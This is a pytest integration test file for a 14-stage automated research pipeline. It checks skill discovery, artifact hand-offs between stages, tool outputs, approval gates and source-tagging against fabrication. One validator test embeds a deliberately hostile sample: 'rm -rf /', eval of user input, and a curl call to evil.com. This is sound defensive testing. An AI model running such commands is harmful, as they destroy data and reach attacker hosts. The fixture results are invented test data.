"""Integration test for the auto-research pipeline.

Simulates the full 14-stage pipeline end-to-end, verifying:
- Stage sub-skills are discoverable and activatable in the registry
- Each stage's instructions reference artifacts produced by prior stages
- Tool outputs (academic_search, validate_experiment_code, ask_human) are
  compatible with what downstream stages expect to consume
- Stage transitions (activate → deactivate → activate next) work correctly
- HITL gates, PIVOT/REFINE loops, and partial execution scoping work
- Anti-fabrication source-tagging in the paper draft is verifiable

Does NOT call the LLM — this tests the *infrastructure* (skill system, tools,
artifact contracts) that the LLM orchestrates at runtime.
"""

import os
import re
import shutil
import tempfile
from pathlib import Path
from typing import Dict, Optional

import pytest
import pytest_asyncio

from copanion.skills.loader import Skill, SkillLoader, SkillMetadata, parse_skill_md
from copanion.skills.registry import SkillRegistry
from copanion.tools.research.academic_search import AcademicSearchTool
from copanion.tools.research.validate_code import ValidateExperimentCodeTool
from copanion.tools.human_ai_coo.ask_human import AskHumanTool

pytestmark = pytest.mark.asyncio(loop_scope="module")

# ---------------------------------------------------------------------------
# Shared fixtures
# ---------------------------------------------------------------------------

SKILLS_DIR = Path(__file__).resolve().parent.parent / "skills"

STAGE_NAMES = [
    "research-topic-init",
    "research-problem-decompose",
    "research-literature-search",
    "research-literature-screen",
    "research-novelty-check",
    "research-method-design",
    "research-experiment-design",
    "research-code-generation",
    "research-experiment-run",
    "research-result-analysis",
    "research-paper-draft",
    "research-review-verification",
    "research-latex-export",
    "research-presentation-review",
]

RESEARCH_SKILL_NAMES = [
    "research-topic-init",
    "research-problem-decompose",
    "research-literature-search",
    "research-literature-screen",
    "research-novelty-check",
    "research-method-design",
    "research-experiment-design",
    "research-code-generation",
    "research-experiment-run",
    "research-result-analysis",
    "research-paper-draft",
    "research-review-verification",
    "research-latex-export",
    "research-presentation-review",
]

# Artifacts each stage is expected to produce (relative to workspace)
STAGE_ARTIFACTS: Dict[str, list] = {
    "research-topic-init": ["topic.md", "hardware.md"],
    "research-problem-decompose": ["problem.md"],
    "research-literature-search": ["candidates.md"],
    "research-literature-screen": [
        "synthesis.md",
        "hypotheses.md",
        "selected.md",
        "paper/references.bib",
    ],
    "research-novelty-check": [
        "novelty.md",
        "LSM/goal_contract.json",
        "LSM/milestone_1_gate.md",
    ],
    "research-method-design": ["method.md"],
    "research-experiment-design": ["experiment_plan.md"],
    "research-code-generation": ["code/experiment.py"],
    "research-experiment-run": ["experiment/results.md", "experiment/run_log.txt"],
    "research-result-analysis": ["analysis.md"],
    "research-paper-draft": ["paper/main.tex"],
    "research-review-verification": [
        "review/verify_draft.py",
        "review/verification_report.md",
        "review/review.md",
        "paper/main.tex",
    ],
    "research-latex-export": [
        "paper/paper.tex",
        "paper/references.bib",
        "deliverables/figures",
    ],
    "research-presentation-review": ["LSM/pdf_review/latest.json"],
}


@pytest.fixture(scope="module")
def registry():
    """Create a skill registry that discovers master + stage sub-skills."""
    reg = SkillRegistry(skill_dirs=[SKILLS_DIR])
    return reg


@pytest.fixture(scope="module")
def workspace(tmp_path_factory):
    """Create a temporary research workspace for the pipeline."""
    ws = tmp_path_factory.mktemp("research") / "gnn-attention"
    ws.mkdir(parents=True)
    (ws / "literature").mkdir()
    (ws / "method").mkdir()
    (ws / "experiment").mkdir()
    (ws / "paper").mkdir()
    (ws / "deliverables").mkdir()
    (ws / "deliverables" / "figures").mkdir()
    return ws


# ---------------------------------------------------------------------------
# 1. Registry discovery — master + all 14 stages
# ---------------------------------------------------------------------------


class TestRegistryDiscovery:
    """Verify stage sub-skills are auto-discovered alongside master skills."""

    def test_master_skill_discovered(self, registry):
        assert registry.get("auto-research") is not None

    def test_all_14_stages_discovered(self, registry):
        for name in STAGE_NAMES:
            skill = registry.get(name)
            assert skill is not None, f"Stage '{name}' not found in registry"

    def test_stage_count(self, registry):
        stage_skills = [
            s for s in registry.list_skills()
            if s in STAGE_NAMES
        ]
        assert len(stage_skills) == len(STAGE_NAMES)

    def test_research_helpers_and_embedded_trainer_present(self, registry):
        for name in ("iai-l1-core-module", "iai-l4-research-progress-renderer"):
            assert registry.get(name) is not None
        method = registry.get("research-method-optimization")
        assert (method.path / "scripts/ml-trainer-light/SKILL.md").is_file()


# ---------------------------------------------------------------------------
# 2. Stage activation / deactivation cycle
# ---------------------------------------------------------------------------


class TestStageActivationCycle:
    """Test that stage sub-skills can be activated, provide context, and be
    deactivated — simulating the stage-transition protocol."""

    def test_activate_master_then_stage(self, registry):
        """Master skill + one stage can be activated sequentially."""
        master = registry.get("auto-research")
        assert master is not None
        stage1 = registry.get("research-topic-init")
        assert stage1 is not None
        assert stage1.name == "research-topic-init"
        assert stage1.path.name == "research-topic-init"
        assert stage1.metadata.parent_skill == "auto-research"
        assert stage1.metadata.legacy_stage_name is None
        assert stage1.metadata.aliases == []

    def test_each_stage_provides_nonempty_instructions(self, registry):
        for name in STAGE_NAMES:
            skill = registry.get(name)
            assert skill.instructions, f"Stage '{name}' has empty instructions"
            assert len(skill.instructions) > 50, f"Stage '{name}' instructions too short"

    def test_stage_transition_chain(self, registry):
        """Simulate activate → deactivate → activate next for all 14 stages."""
        active: Optional[Skill] = None
        for name in STAGE_NAMES:
            # Deactivate previous
            if active is not None:
                active = None  # executor.deactivate_skill()
            # Activate next
            skill = registry.get(name)
            assert skill is not None, f"Cannot activate '{name}'"
            active = skill
        # After full chain, the last stage should be active
        assert active is not None
        assert active.name == registry.canonical_name("research-presentation-review")


# ---------------------------------------------------------------------------
# 3. Artifact contract — each stage references prior stage outputs
# ---------------------------------------------------------------------------


class TestArtifactContracts:
    """Verify that each stage's instructions reference the files
    produced by its predecessor stages. This catches filename mismatches
    that are invisible at the individual-skill level."""

    def _get_instructions(self, registry, stage_name: str) -> str:
        return registry.get(stage_name).instructions

    def test_stage02_reads_goal(self, registry):
        instr = self._get_instructions(registry, "research-problem-decompose")
        assert "topic.md" in instr
        assert "goal.md" in instr

    def test_stage03_reads_problem_tree(self, registry):
        instr = self._get_instructions(registry, "research-literature-search")
        assert "problem.md" in instr
        assert "problem_tree.md" in instr

    def test_stage04_reads_candidates(self, registry):
        instr = self._get_instructions(registry, "research-literature-screen")
        assert "candidates.md" in instr

    def test_stage05_reads_hypotheses(self, registry):
        instr = self._get_instructions(registry, "research-novelty-check")
        assert "hypotheses.md" in instr

    def test_stage06_reads_synthesis_and_hypotheses(self, registry):
        instr = self._get_instructions(registry, "research-method-design")
        assert "synthesis.md" in instr
        assert "hypotheses.md" in instr
        assert "novelty.md" in instr

    def test_stage07_reads_method_design(self, registry):
        instr = self._get_instructions(registry, "research-experiment-design")
        assert "method.md" in instr

    def test_stage08_reads_plan_and_design(self, registry):
        instr = self._get_instructions(registry, "research-code-generation")
        assert "experiment_plan.md" in instr
        assert "method.md" in instr

    def test_stage09_reads_plan(self, registry):
        instr = self._get_instructions(registry, "research-experiment-run")
        assert "plan.md" in instr

    def test_stage10_reads_results_and_hypotheses(self, registry):
        instr = self._get_instructions(registry, "research-result-analysis")
        assert "results.md" in instr
        assert "results.jsonl" in instr
        assert "Inventory and read result artifacts" in instr
        assert "do **not** repeatedly call `read_file` on the missing markdown" in instr
        assert "run_log.txt" in instr
        assert "hypotheses.md" in instr

    def test_stage11_reads_all_prior_results(self, registry):
        instr = self._get_instructions(registry, "research-paper-draft")
        for artifact in ("synthesis.md", "hypotheses.md", "analysis.md", "results.md", "candidates.md"):
            assert artifact in instr, f"Stage 11 missing reference to {artifact}"

    def test_stage12_reads_the_working_manuscript(self, registry):
        instr = self._get_instructions(registry, "research-review-verification")
        assert "main.tex" in instr
        assert "candidates.md" in instr
        assert "results.md" in instr

    def test_stage13_reads_revised_and_candidates(self, registry):
        instr = self._get_instructions(registry, "research-latex-export")
        assert "main.tex" in instr
        assert "candidates.md" in instr


# ---------------------------------------------------------------------------
# 4. Tool integration — tools produce outputs compatible with stage expectations
# ---------------------------------------------------------------------------


class TestToolIntegration:
    """Test that tool outputs match what downstream stages expect to consume."""

    @pytest_asyncio.fixture
    async def search_tool(self):
        return AcademicSearchTool(s2_api_key="", openalex_email="")

    @pytest_asyncio.fixture
    async def validate_tool(self):
        return ValidateExperimentCodeTool()

    @pytest_asyncio.fixture
    async def ask_tool(self):
        return AskHumanTool(input_fn=None)

    # -- academic_search output → candidates.md format --

    async def test_academic_search_output_format_for_stage3(self, search_tool, monkeypatch):
        """academic_search output should provide all metadata fields that
        Stage 3 instructions tell the agent to write to candidates.md."""
        # Mock S2 to return structured data
        async def mock_s2(self, query, max_results, year_from, year_to):
            return [
                {
                    "title": "Graph Attention Networks",
                    "authors": ["Petar Veličković", "Guillem Cucurull"],
                    "year": 2018,
                    "venue": "ICLR",
                    "doi": "10.48550/arXiv.1710.10903",
                    "arxiv_id": "1710.10903",
                    "citation_count": 12345,
                    "abstract": "We present graph attention networks (GATs)...",
                    "url": "https://arxiv.org/abs/1710.10903",
                    "source": "semantic_scholar",
                },
            ]

        monkeypatch.setattr(AcademicSearchTool, "_search_semantic_scholar", mock_s2)
        result = await search_tool.execute(query="graph attention networks", max_results=5)

        # Stage 3 instructions require: Title, Authors, Year, Venue, DOI, arXiv ID,
        # Citation count, Abstract
        assert "Graph Attention Networks" in result
        assert "Petar" in result
        assert "2018" in result
        assert "ICLR" in result
        assert "1710.10903" in result
        assert "12345" in result  # citation count
        assert "GATs" in result  # from abstract

    # -- validate_experiment_code output → Stage 8 expectations --

    async def test_validate_code_pass_for_safe_experiment(self, validate_tool):
        """A clean experiment script should pass validation (Stage 8 requirement)."""
        safe_code = '''
import torch
import numpy as np

def train(model, data):
    optimizer = torch.optim.Adam(model.parameters(), lr=0.01)
    for epoch in range(100):
        loss = model(data)
        loss.backward()
        optimizer.step()
    return model

if __name__ == "__main__":
    print("Training complete")
'''
        result = await validate_tool.execute(code=safe_code)
        assert "VALIDATION PASSED" in result

    async def test_validate_code_fail_blocks_dangerous_code(self, validate_tool):
        """Dangerous code should fail validation — Stage 8 must fix before running."""
        dangerous_code = '''
import subprocess
import os

os.system("rm -rf /")
eval(input("code: "))

if __name__ == "__main__":
    subprocess.run(["curl", "http://evil.com"], shell=True)
'''
        result = await validate_tool.execute(code=dangerous_code)
        assert "VALIDATION FAILED" in result
        assert "subprocess" in result.lower() or "Blocked import" in result

    async def test_validate_code_reads_from_workspace_file(self, validate_tool, workspace):
        """validate_experiment_code should read from file_path (Stage 8 uses this)."""
        code_file = workspace / "experiment" / "experiment.py"
        code_file.write_text(
            'import torch\nprint("hello")\nif __name__ == "__main__": pass\n',
            encoding="utf-8",
        )
        result = await validate_tool.execute(file_path=str(code_file))
        assert "VALIDATION PASSED" in result

    # -- ask_human auto-approval → Stage 5, 6, 10 gates --

    async def test_ask_human_auto_approval_for_autonomous_runs(self, monkeypatch):
        """When BYPASS_APPROVALS=True, HITL gates are auto-approved."""
        from copanion.utils.config import Settings
        mock_settings = Settings(
            openai_api_key="test",
            bypass_approvals=True,
        )
        monkeypatch.setattr("copanion.tools.human_ai_coo.ask_human.get_settings", lambda: mock_settings)
        tool = AskHumanTool()
        result = await tool.execute(
            question="Proceed with experiments after novelty check?",
            context="3 hypotheses validated as novel",
        )
        # Simple yes/no approval gate — should get a positive response
        assert "proceed" in result.lower()

    async def test_ask_human_custom_fn_for_channel_mode(self):
        """In channel mode, ask_human forwards to custom input_fn."""
        responses = []

        async def channel_reply(prompt: str) -> str:
            responses.append(prompt)
            return "Approved — focus on hypothesis 2"

        tool = AskHumanTool(input_fn=channel_reply)
        # Bypass approval check
        from unittest.mock import patch, MagicMock
        with patch("copanion.tools.human_ai_coo.ask_human.get_settings") as ms:
            ms.return_value.bypass_approvals = False
            result = await tool.execute(
                question="Which hypothesis to pursue?",
                context="Novelty check complete",
            )
        assert result == "Approved — focus on hypothesis 2"
        assert "Novelty check complete" in responses[0]


# ---------------------------------------------------------------------------
# 5. Full pipeline simulation — write artifacts, verify cross-stage reads
# ---------------------------------------------------------------------------


class TestFullPipelineSimulation:
    """Simulate the full 14-stage pipeline by writing mock artifacts at each
    stage and verifying the next stage's instructions can reference them.

    This catches:
    - Filename mismatches between stages
    - Missing directories
    - Broken PIVOT / REFINE loop references
    - Source-tag format issues in the paper draft
    """

    def _write_artifact(self, workspace: Path, rel_path: str, content: str):
        """Write a mock artifact file."""
        full = workspace / rel_path
        full.parent.mkdir(parents=True, exist_ok=True)
        full.write_text(content, encoding="utf-8")

    def _artifacts_referenced_in(self, instructions: str) -> list:
        """Extract file names referenced in stage instructions (*.md, *.py, *.txt)."""
        return re.findall(r"[\w/]+\.(?:md|py|txt|tex|bib)", instructions)

    def test_stage01_produces_artifacts(self, workspace, registry):
        self._write_artifact(workspace, "topic.md", (
            "# Research Goal\n"
            "Investigate attention mechanisms in GNNs for node classification.\n"
            "## SMART\n- Specific: GNN attention\n- Measurable: +2% accuracy\n"
        ))
        self._write_artifact(workspace, "hardware.md", (
            "# Hardware\n- GPU: NVIDIA A100 (1x)\n- RAM: 64GB\n- CPUs: 16\n"
        ))
        for f in STAGE_ARTIFACTS["research-topic-init"]:
            assert (workspace / f).is_file(), f"Missing artifact: {f}"

    def test_stage02_consumes_goal_produces_tree(self, workspace, registry):
        # Stage 2 reads topic.md.
        assert (workspace / "topic.md").is_file(), "Stage 1 artifact missing"
        self._write_artifact(workspace, "problem.md", (
            "# Problem Tree\n"
            "## Sub-questions\n"
            "1. Does multi-head attention improve GNN expressivity?\n"
            "2. Can attention reduce over-smoothing?\n"
            "## Hypotheses\n"
            "H1: Multi-head GAT outperforms GCN on heterophilic graphs\n"
            "H2: Attention-weighted message passing reduces over-smoothing\n"
            "## Success Metrics\n"
            "- Primary: Node classification accuracy on Cora, CiteSeer, PubMed\n"
            "- Baseline: GCN (Kipf & Welling, 2017)\n"
            "## Target Venue\nNeurIPS\n"
        ))
        assert (workspace / "problem.md").is_file()

    def test_stage03_consumes_tree_produces_candidates(self, workspace, registry):
        assert (workspace / "problem.md").is_file()
        self._write_artifact(workspace, "candidates.md", (
            "### Graph Attention Networks\n"
            "- **Authors**: Veličković et al.\n"
            "- **Year**: 2018\n"
            "- **Venue**: ICLR\n"
            "- **DOI**: 10.48550/arXiv.1710.10903\n"
            "- **arXiv ID**: 1710.10903\n"
            "- **Citation count**: 12345\n"
            "- **Abstract**: We present graph attention networks...\n\n"
            "### Semi-Supervised Classification with GCN\n"
            "- **Authors**: Kipf, Welling\n"
            "- **Year**: 2017\n"
            "- **Venue**: ICLR\n"
            "- **DOI**: N/A\n"
            "- **arXiv ID**: 1609.02907\n"
            "- **Citation count**: 20000\n"
            "- **Abstract**: We present a scalable approach...\n"
        ))
        content = (workspace / "candidates.md").read_text(encoding="utf-8")
        # Stage 3 grounding rule: all metadata from tool output, not memory
        assert "N/A" in content  # demonstrates proper handling of missing fields

    def test_stage04_consumes_candidates_produces_synthesis(self, workspace, registry):
        assert (workspace / "candidates.md").is_file()
        self._write_artifact(workspace, "synthesis.md", (
            "# Literature Synthesis\n"
            "## Theme 1: Attention in GNNs\n"
            "GAT (Veličković, 2018) introduced attention...\n"
            "## Gaps\n"
            "1. No work combines multi-head attention with over-smoothing prevention\n"
        ))
        self._write_artifact(workspace, "hypotheses.md", (
            "# Hypotheses\n"
            "## H1: Regularized Multi-Head Attention\n"
            "Claim: Adding attention entropy regularization prevents over-smoothing\n"
            "Falsifiable: measure smoothing ratio at depth 4, 8, 16\n"
            "Gap: synthesis.md Gap #1\n"
        ))
        self._write_artifact(workspace, "selected.md", (
            "# Selected Papers\n"
            "- Graph Attention Networks (Veličković et al., 2018) — High — key: velickovic2018\n"
            "- Semi-Supervised Classification with GCN (Kipf and Welling, 2017) — High — key: kipf2017\n"
        ))
        self._write_artifact(workspace, "paper/references.bib", (
            "@inproceedings{velickovic2018,\n"
            "  title={Graph Attention Networks},\n"
            "  author={Velickovic, Petar},\n"
            "  year={2018}\n"
            "}\n"
            "@inproceedings{kipf2017,\n"
            "  title={Semi-Supervised Classification with Graph Convolutional Networks},\n"
            "  author={Kipf, Thomas and Welling, Max},\n"
            "  year={2017}\n"
            "}\n"
        ))
        assert (workspace / "candidates.md").is_file()
        assert (workspace / "synthesis.md").is_file()
        assert (workspace / "hypotheses.md").is_file()
        assert (workspace / "selected.md").is_file()
        assert (workspace / "paper/references.bib").is_file()

    def test_stage05_consumes_hypotheses_produces_novelty_check(self, workspace, registry):
        assert (workspace / "hypotheses.md").is_file()
        self._write_artifact(workspace, "novelty.md", (
            "## H1: Regularized Multi-Head Attention\n"
            "- **Novelty assessment**: Incremental\n"
            "- **Closest prior work**: DropEdge (Rong et al., 2020)\n"
            "- **Our differentiation**: attention-based rather than edge-dropping\n"
            "- **Recommendation**: Proceed\n"
        ))
        self._write_artifact(
            workspace,
            "LSM/goal_contract.json",
            '{"source_file":"goal.md","verdict":"ACCEPT_GOAL","approved":true}\n',
        )
        self._write_artifact(
            workspace,
            "LSM/milestone_1_gate.md",
            "# Milestone 1 Gate\n\nVerdict: ACCEPT_GOAL\n",
        )
        assert (workspace / "novelty.md").is_file()
        assert (workspace / "LSM/goal_contract.json").is_file()
        assert (workspace / "LSM/milestone_1_gate.md").is_file()

    def test_stage06_consumes_novelty_produces_design(self, workspace, registry):
        for f in ("synthesis.md", "hypotheses.md", "novelty.md"):
            assert (workspace / f).is_file(), f"Missing prerequisite: {f}"
        self._write_artifact(workspace, "method.md", (
            "# Method: Entropy-Regularized GAT (ER-GAT)\n"
            "## Core Idea\n"
            "Add attention entropy regularization to standard GAT.\n"
            "## Architecture\n"
            "- Input: node features X, adjacency A\n"
            "- Multi-head attention (K=8)\n"
            "- Entropy regularizer: L_ent = -sum(alpha * log(alpha))\n"
            "- Loss: L_ce + lambda * L_ent\n"
            "## Hyperparameters\n"
            "- lambda: 0.01 (grid search 0.001-0.1)\n"
            "- heads: 8\n"
        ))
        assert (workspace / "method.md").is_file()

    def test_stage07_consumes_design_produces_plan(self, workspace, registry):
        assert (workspace / "method.md").is_file()
        self._write_artifact(workspace, "experiment_plan.md", (
            "# Experiment Plan\n"
            "## Datasets\n- Cora, CiteSeer, PubMed (standard splits)\n"
            "## Baselines\n- GCN, GAT, GraphSAGE\n"
            "## Proposed\n- ER-GAT (our method)\n"
            "## Ablations\n"
            "- ER-GAT without entropy reg (= vanilla GAT)\n"
            "- ER-GAT with different lambda values\n"
            "## Metrics\n- Accuracy (primary), F1-macro\n"
            "## Compute Budget\n- ~2 GPU-hours total\n"
        ))
        assert (workspace / "experiment_plan.md").is_file()

    async def test_stage08_validates_and_produces_code(self, workspace, registry):
        """Stage 8: write code, validate it, confirm it passes."""
        assert (workspace / "experiment_plan.md").is_file()
        code = '''"""ER-GAT Experiment."""
import argparse
import json
import torch
import torch.nn.functional as F
import numpy as np

class ERGAT(torch.nn.Module):
    def __init__(self, in_dim, hidden_dim, out_dim, heads=8, lam=0.01):
        super().__init__()
        self.heads = heads
        self.lam = lam
        # Simplified for test
        self.linear = torch.nn.Linear(in_dim, out_dim)

    def forward(self, x):
        return self.linear(x)

def train_and_eval(method, dataset_name):
    # Placeholder — real code would load data and train
    results = {"method": method, "dataset": dataset_name, "accuracy": 0.832, "f1": 0.815}
    return results

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--method", default="er-gat")
    parser.add_argument("--dataset", default="cora")
    args = parser.parse_args()
    results = train_and_eval(args.method, args.dataset)
    print(json.dumps(results))
'''
        self._write_artifact(workspace, "code/experiment.py", code)

        # Validate using the actual tool
        validator = ValidateExperimentCodeTool()
        result = await validator.execute(file_path=str(workspace / "code/experiment.py"))
        assert "VALIDATION PASSED" in result, f"Experiment code should pass validation: {result}"

    def test_stage09_consumes_code_produces_results(self, workspace, registry):
        assert (workspace / "experiment/experiment.py").is_file()
        results_table = (
            "# Experiment Results\n\n"
            "| Method | Dataset | Accuracy | F1 |\n"
            "|--------|---------|----------|----|\n"
            "| GCN | Cora | 81.5 | 79.2 |\n"
            "| GAT | Cora | 83.0 | 81.1 |\n"
            "| ER-GAT | Cora | 84.2 | 82.7 |\n"
            "| ER-GAT (no reg) | Cora | 83.1 | 81.3 |\n"
        )
        self._write_artifact(workspace, "experiment/results.md", results_table)
        self._write_artifact(workspace, "experiment/run_log.txt", (
            "[2026-03-31 10:00:00] Training GCN on Cora...\n"
            "[2026-03-31 10:00:30] GCN accuracy: 81.5, F1: 79.2\n"
            "[2026-03-31 10:01:00] Training GAT on Cora...\n"
            "[2026-03-31 10:01:30] GAT accuracy: 83.0, F1: 81.1\n"
            "[2026-03-31 10:02:00] Training ER-GAT on Cora...\n"
            "[2026-03-31 10:02:30] ER-GAT accuracy: 84.2, F1: 82.7\n"
            "[2026-03-31 10:03:00] Training ER-GAT (no reg) on Cora...\n"
            "[2026-03-31 10:03:30] ER-GAT (no reg) accuracy: 83.1, F1: 81.3\n"
        ))
        assert (workspace / "experiment/results.md").is_file()
        assert (workspace / "experiment/run_log.txt").is_file()

    def test_stage10_consumes_results_decides_proceed(self, workspace, registry):
        assert (workspace / "experiment/results.md").is_file()
        assert (workspace / "experiment/run_log.txt").is_file()
        self._write_artifact(workspace, "analysis.md", (
            "# Result Analysis\n"
            "## Quantitative\n"
            "ER-GAT achieves 84.2% accuracy on Cora, +1.2% over GAT baseline.\n"
            "Ablation confirms entropy reg contributes +1.1% (83.1 → 84.2).\n"
            "## Decision: PROCEED\n"
            "Proposed method outperforms all baselines. Moving to paper writing.\n"
        ))
        content = (workspace / "analysis.md").read_text(encoding="utf-8")
        assert "PROCEED" in content

    def test_stage11_produces_source_tagged_draft(self, workspace, registry):
        """Stage 11: Paper draft with anti-fabrication source tags."""
        for f in ("synthesis.md", "hypotheses.md", "analysis.md",
                   "experiment/results.md", "candidates.md"):
            assert (workspace / f).is_file(), f"Missing prerequisite: {f}"

        draft = (
            "# Entropy-Regularized Graph Attention Networks\n\n"
            "## Abstract\n"
            "We propose ER-GAT, a graph attention network with entropy regularization.\n\n"
            "## Introduction\n"
            "Graph neural networks have shown promise... "
            "Veličković et al. (2018) introduced GAT [source: candidates.md#L1].\n\n"
            "## Related Work\n"
            "GAT achieves 83.0% on Cora [source: candidates.md#L4].\n\n"
            "## Method\n"
            "We add entropy regularization to standard multi-head attention.\n\n"
            "## Results\n"
            "ER-GAT achieves 84.2% accuracy [source: experiment/results.md#L5] "
            "compared to GAT's 83.0% [source: experiment/results.md#L4]. "
            "The ablation shows entropy regularization contributes +1.1% "
            "[source: experiment/results.md#L6].\n\n"
            "## Conclusion\n"
            "Entropy regularization improves attention diversity in GNNs.\n"
        )
        self._write_artifact(workspace, "paper/main.tex", draft)

        # Verify source tags are parseable (Stage 12 needs to extract these)
        source_tags = re.findall(r"\[source:\s*([^\]]+)\]", draft)
        assert len(source_tags) >= 3, f"Expected ≥3 source tags, got {len(source_tags)}"

        # Verify all source tag file references exist in workspace
        for tag in source_tags:
            file_ref = tag.split("#")[0].strip()
            assert (workspace / file_ref).is_file(), (
                f"Source tag references non-existent file: {file_ref}"
            )

    async def test_stage12_verify_draft_script_is_valid(self, workspace, registry):
        """Stage 12: The auto-generated verification script must itself
        pass our validate_experiment_code tool."""
        verify_script = '''"""Verify draft.md source tags and citations."""
import re
import sys
from pathlib import Path

workspace = Path(__file__).parent.parent

def main():
    draft = (workspace / "paper" / "draft.md").read_text(encoding="utf-8")
    errors = []

    # Check source tags resolve
    tags = re.findall(r"\\[source:\\s*([^\\]]+)\\]", draft)
    for tag in tags:
        parts = tag.split("#")
        file_ref = parts[0].strip()
        if not (workspace / file_ref).is_file():
            errors.append(f"Missing file: {file_ref}")

    # Check citations exist in candidates
    candidates = (workspace / "literature" / "candidates.md").read_text(encoding="utf-8")
    # Simple check: any author name referenced should appear in candidates
    # (Real verification would be more thorough)

    # Check results numbers exist in results.md
    results_text = (workspace / "experiment" / "results.md").read_text(encoding="utf-8")
    numbers_in_draft = re.findall(r"(\\d+\\.\\d+)%", draft)
    for num in numbers_in_draft:
        if num not in results_text:
            errors.append(f"Number {num} not found in results.md")

    report_path = workspace / "paper" / "verification_report.md"
    if errors:
        report_path.write_text(
            "# VERIFICATION FAILED\\n" + "\\n".join(f"- {e}" for e in errors),
            encoding="utf-8",
        )
        sys.exit(1)
    else:
        report_path.write_text("# VERIFICATION PASSED\\nAll checks passed.", encoding="utf-8")
        sys.exit(0)

if __name__ == "__main__":
    main()
'''
        self._write_artifact(workspace, "review/verify_draft.py", verify_script)

        validator = ValidateExperimentCodeTool()
        result = await validator.execute(
            file_path=str(workspace / "review/verify_draft.py")
        )
        assert "VALIDATION PASSED" in result, (
            f"Verification script should be safe to run: {result}"
        )

    def test_stage12_produces_review_and_revised(self, workspace, registry):
        self._write_artifact(workspace, "review/verification_report.md",
                             "# VERIFICATION PASSED\nAll checks passed.")
        self._write_artifact(workspace, "review/review.md", (
            "# Multi-Model Review\n"
            "## Factual Accuracy: PASS\n"
            "## Logical Coherence: PASS\n"
            "## Unsupported Claims: None found\n"
            "## Suggestions\n"
            "- Add runtime comparison\n"
            "- Clarify entropy regularization formula\n"
        ))
        # Revised draft: source tags stripped
        draft = (workspace / "paper/main.tex").read_text(encoding="utf-8")
        revised = re.sub(r"\s*\[source:[^\]]+\]", "", draft)
        self._write_artifact(workspace, "paper/main.tex", revised)

        # Verify source tags are stripped
        revised_content = (workspace / "paper/main.tex").read_text(encoding="utf-8")
        assert "[source:" not in revised_content, "Source tags should be stripped in revised.md"

    def test_stage13_produces_deliverables(self, workspace, registry):
        assert (workspace / "paper/main.tex").is_file()
        assert (workspace / "candidates.md").is_file()

        # Simulate LaTeX output
        self._write_artifact(workspace, "paper/paper.tex", (
            "\\documentclass{article}\n"
            "\\begin{document}\n"
            "\\title{Entropy-Regularized Graph Attention Networks}\n"
            "\\maketitle\n"
            "\\section{Introduction}\n"
            "We propose ER-GAT...\n"
            "\\cite{velickovic2018gat}\n"
            "\\bibliography{references}\n"
            "\\end{document}\n"
        ))
        self._write_artifact(workspace, "paper/references.bib", (
            "@inproceedings{velickovic2018gat,\n"
            "  title={Graph Attention Networks},\n"
            "  author={Veli{\\v{c}}kovi{\\'c}, Petar and Cucurull, Guillem},\n"
            "  booktitle={ICLR},\n"
            "  year={2018},\n"
            "}\n"
        ))
        # Simulate a figure
        (workspace / "deliverables" / "figures" / "accuracy_comparison.pdf").write_text(
            "fake-pdf", encoding="utf-8"
        )
        assert (workspace / "paper/paper.tex").is_file()
        assert (workspace / "paper/references.bib").is_file()
        assert (workspace / "deliverables/figures").is_dir()

    def test_stage14_produces_digest_review_pointer(self, workspace, registry):
        self._write_artifact(
            workspace,
            "LSM/pdf_review/latest.json",
            '{"pdf_sha256":"digest","review_path":"review.json"}\n',
        )
        assert (workspace / "LSM/pdf_review/latest.json").is_file()

    def test_all_expected_artifacts_present(self, workspace, registry):
        """After the full pipeline, every expected artifact should exist."""
        missing = []
        for stage, artifacts in STAGE_ARTIFACTS.items():
            for artifact in artifacts:
                path = workspace / artifact
                if not (path.is_file() or path.is_dir()):
                    missing.append(f"{stage}: {artifact}")
        assert not missing, f"Missing artifacts: {missing}"


# ---------------------------------------------------------------------------
# 6. PIVOT / REFINE loop — verify branching references
# ---------------------------------------------------------------------------


class TestDecisionLoops:
    """Test PIVOT and REFINE decision paths at Stage 10."""

    def test_refine_goes_back_to_stage09(self, registry):
        instr = registry.get("research-result-analysis").instructions
        assert "research-experiment-run" in instr

    def test_pivot_goes_back_to_stage05(self, registry):
        instr = registry.get("research-result-analysis").instructions
        assert "research-novelty-check" in instr

    def test_proceed_goes_to_stage11(self, registry):
        instr = registry.get("research-result-analysis").instructions
        assert "research-paper-draft" in instr

    def test_refine_and_pivot_are_in_decision_rules(self, registry):
        instr = registry.get("research-result-analysis").instructions
        assert "PROCEED" in instr
        assert "REFINE" in instr
        assert "PIVOT" in instr

    def test_pivot_max_count(self, registry):
        """Stage 10 should mention max 2 pivots."""
        instr = registry.get("research-result-analysis").instructions
        assert "2" in instr  # max 2 pivots


# ---------------------------------------------------------------------------
# 7. Partial execution scoping
# ---------------------------------------------------------------------------


class TestPartialExecution:
    """Verify master skill contains partial execution scoping."""

    def test_literature_review_scope(self, registry):
        master = registry.get("auto-research")
        assert "literature review" in master.instructions.lower()

    def test_paper_writing_scope(self, registry):
        master = registry.get("auto-research")
        # Should mention writing from existing results
        instr = master.instructions.lower()
        assert "write" in instr or "paper" in instr

    def test_review_only_scope(self, registry):
        master = registry.get("auto-research")
        assert "12" in master.instructions  # Stage 12 only


# ---------------------------------------------------------------------------
# 8. Anti-fabrication — source tag format verification
# ---------------------------------------------------------------------------


class TestAntiFabrication:
    """Verify the anti-fabrication mechanisms in the skill instructions."""

    def test_stage11_requires_source_tags(self, registry):
        instr = registry.get("research-paper-draft").instructions
        assert "[source:" in instr
        assert "experiment/results.md" in instr
        assert "candidates.md" in instr

    def test_stage12_strips_source_tags(self, registry):
        instr = registry.get("research-review-verification").instructions
        assert "strip" in instr.lower() or "Strip" in instr

    def test_source_tag_format_is_consistent(self, registry):
        """All source tag examples in stage instructions should follow the
        same format: [source: relative_path#Lnn]"""
        for stage in ("research-paper-draft",):
            instr = registry.get(stage).instructions
            tags = re.findall(r"\[source:\s*([^\]]+)\]", instr)
            assert len(tags) > 0, f"No source tag examples in {stage}"
            for tag in tags:
                # Should contain a file reference
                assert "/" in tag or ".md" in tag or ".txt" in tag, (
                    f"Source tag '{tag}' doesn't reference a file"
                )

    def test_stage12_verification_script_references(self, registry):
        """Stage 12 should instruct agent to verify citations AND numbers."""
        instr = registry.get("research-review-verification").instructions
        assert "citation" in instr.lower() or "Citation" in instr
        assert "number" in instr.lower() or "Number" in instr
        assert "candidates.md" in instr
        assert "results.md" in instr


# ---------------------------------------------------------------------------
# 9. Template availability for Paper Draft
# ---------------------------------------------------------------------------


